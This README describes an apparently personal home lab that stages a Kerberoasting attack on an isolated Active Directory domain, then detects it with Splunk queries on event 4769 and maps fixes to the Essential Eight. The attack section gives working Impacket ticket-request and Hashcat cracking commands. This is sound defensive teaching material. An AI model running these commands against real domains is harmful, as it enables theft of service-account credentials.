# Active Directory Attack & Detection Lab — Kerberoasting

A self-contained home lab that builds a small Windows Active Directory environment, carries out a **Kerberoasting** attack against it from Kali Linux, and then **detects that same attack** in Splunk. It walks through the full story end to end: the attacker's side, the defender's side, and the governance controls that would have prevented it.

> **Note on naming:** All host names, domain names and user names in this lab (e.g. `stuxnet.local`, `Neo Anderson`, `Honeypot`) are fictional and chosen purely for fun. They don't refer to any real organisation, person or system.

---

## Why this lab

Kerberoasting is one of the most common real-world Active Directory attacks: any authenticated domain user can request a service ticket for an account that has a Service Principal Name (SPN), then crack that ticket offline to recover the account's password — no admin rights required. This lab demonstrates:

- **Offensive (pentest):** requesting and cracking the service ticket.
- **Defensive (SOC):** catching the attack in Splunk via Windows Security event `4769`, and tuning the detection to remove false positives.
- **Governance (GRC):** mapping the weakness and fixes to the ASD *Essential Eight*.

---

## Lab architecture

All machines run in VirtualBox on a single isolated **host-only** network (`10.0.0.0/24`) with no internet access.

```mermaid
graph TD
    subgraph "Host-only network 10.0.0.0/24 (isolated, no internet)"
        DC[("DC01 — 10.0.0.1<br/>Windows Server 2022<br/>Domain Controller: stuxnet.local<br/>Sysmon + Splunk Universal Forwarder")]
        HP[("Honeypot — 10.0.0.2<br/>Windows 11 Enterprise<br/>Domain workstation")]
        KALI[("Kali — 10.0.0.3<br/>Attacker<br/>Impacket + Hashcat")]
        HOST[("Host PC — 10.0.0.254<br/>Splunk Enterprise<br/>Indexer / search head")]
    end

    DC -- "Security, System & Sysmon logs (TCP 9997)" --> HOST
    HP -- "logs (TCP 9997)" --> HOST
    KALI -- "Kerberos TGS request (attack)" --> DC
    HOST -. "detection queries" .-> HOST
```

| Host | IP | Role |
|------|------|------|
| DC01 | 10.0.0.1 | Server 2022 domain controller, `stuxnet.local` |
| Honeypot | 10.0.0.2 | Windows 11 domain-joined workstation |
| Kali | 10.0.0.3 | Attacker (Impacket, Hashcat) |
| Host PC | 10.0.0.254 | Splunk Enterprise (log collection & search) |

---

## The attack path

```mermaid
sequenceDiagram
    participant A as Attacker (Kali)
    participant U as Foothold: nanderson<br/>(standard domain user)
    participant DC as DC01 (KDC)
    participant H as Hashcat (offline)

    A->>U: Authenticate as a normal domain user
    U->>DC: Request TGS for SPN MSSQLSvc/dc01.stuxnet.local:1433
    DC-->>U: Service ticket (encrypted with svc_sql's NTLM hash, RC4 / etype 0x17)
    A->>H: Feed $krb5tgs$ hash + rockyou wordlist
    H-->>A: Cracked password for svc_sql
    Note over A,DC: Attacker now holds service-account credentials — no admin required
```

**Technique:** [T1558.003 — Steal or Forge Kerberos Tickets: Kerberoasting](https://attack.mitre.org/techniques/T1558/003/) (MITRE ATT&CK).

### Steps (from Kali)

1. Request the service ticket as a standard domain user:
   ```bash
   impacket-GetUserSPNs -request -dc-ip 10.0.0.1 stuxnet.local/nanderson -outputfile kerberoast.hash
   ```
2. Crack it offline with Hashcat (mode `13100` = Kerberos 5 TGS-REP, etype 23):
   ```bash
   hashcat -m 13100 kerberoast.hash /usr/share/wordlists/rockyou.txt
   ```

The `svc_sql` account was deliberately configured with a weak password and an SPN, making it Kerberoastable. It cracked in **under 10 seconds**.

---

## The detection (Splunk)

The service-ticket request is logged on the domain controller as **Event ID 4769**. A request using **RC4 encryption (`Ticket_Encryption_Type = 0x17`)** is a strong Kerberoasting indicator, because modern Kerberos prefers AES — attackers request RC4 because it is faster to crack.

**Baseline detection:**
```spl
index=* source="WinEventLog:Security" EventCode=4769 Ticket_Encryption_Type=0x17
| table _time, Account_Name, Service_Name, Client_Address, Ticket_Encryption_Type
```

**Tuned detection** (excludes computer accounts, which legitimately request RC4 tickets and generate noise):
```spl
index=* source="WinEventLog:Security" EventCode=4769 Ticket_Encryption_Type=0x17 Account_Name!="*$*"
| table _time, Account_Name, Service_Name, Client_Address, Ticket_Encryption_Type
```

The tuned query isolates exactly the attack: user `nanderson` requesting a ticket for `svc_sql`, sourced from the attacker at `10.0.0.3`.

See [detections/kerberoast-detection.md](detections/kerberoast-detection.md) for the full detection notes and how to turn this into a scheduled alert.

---

## Evidence

| Stage | Screenshot |
|-------|-----------|
| Lab accounts in AD: `Neo Anderson` and the `SQL Service` (`svc_sql`) account in the Lab Users OU | [07](screenshots/07-ad-lab-accounts.png) |
| Lab network connectivity (host → DC01) | [01](screenshots/01-host-to-dc01-ping.png) |
| DC01 logs flowing into Splunk (Security, System, Sysmon) | [02](screenshots/02-dc01-logs-in-splunk.png) |
| Service ticket requested with Impacket | [03](screenshots/03-kerberoast-getuserspns.png) |
| Ticket cracked with Hashcat | [04](screenshots/04-kerberoast-crack.png) |
| Attack caught in Splunk (with noise) | [05](screenshots/05-splunk-kerberoast-detection.png) |
| Tuned detection (noise removed) | [06](screenshots/06-splunk-detection-filtered.png) |

---

## Remediation & governance

| Fix | Why it works |
|-----|--------------|
| Use **group Managed Service Accounts (gMSA)** for service accounts | Passwords are 120+ characters, randomly generated and auto-rotated — effectively uncrackable. |
| Enforce **long, complex passwords** on any remaining manual service accounts | Removes the offline-cracking shortcut. |
| **Disable RC4** for Kerberos (AES only) | Removes the weak-cipher ticket attackers rely on. |
| **Monitor Event 4769** for RC4 requests from user accounts | The detection in this repo. |

### Mapping to the ASD Essential Eight

| Essential Eight control | Relevance |
|-------------------------|-----------|
| **Restrict administrative privileges** | Service accounts should be least-privilege; a cracked over-privileged account is far more damaging. |
| **Multi-factor authentication** | Limits how far recovered credentials can be reused. |
| **Regular backups / monitoring maturity** | Centralised logging (Splunk) and alerting raise detection maturity. |

A full write-up is in [reports/kerberoast-pentest-report.md](reports/kerberoast-pentest-report.md).

---

## Tooling

- **VirtualBox** — virtualisation
- **Windows Server 2022** (eval) — domain controller
- **Windows 11 Enterprise** (eval) — workstation
- **Kali Linux 2026.4** — attacker (Impacket, Hashcat)
- **Sysmon** (SwiftOnSecurity config) — endpoint telemetry
- **Splunk Enterprise** + Universal Forwarder — SIEM
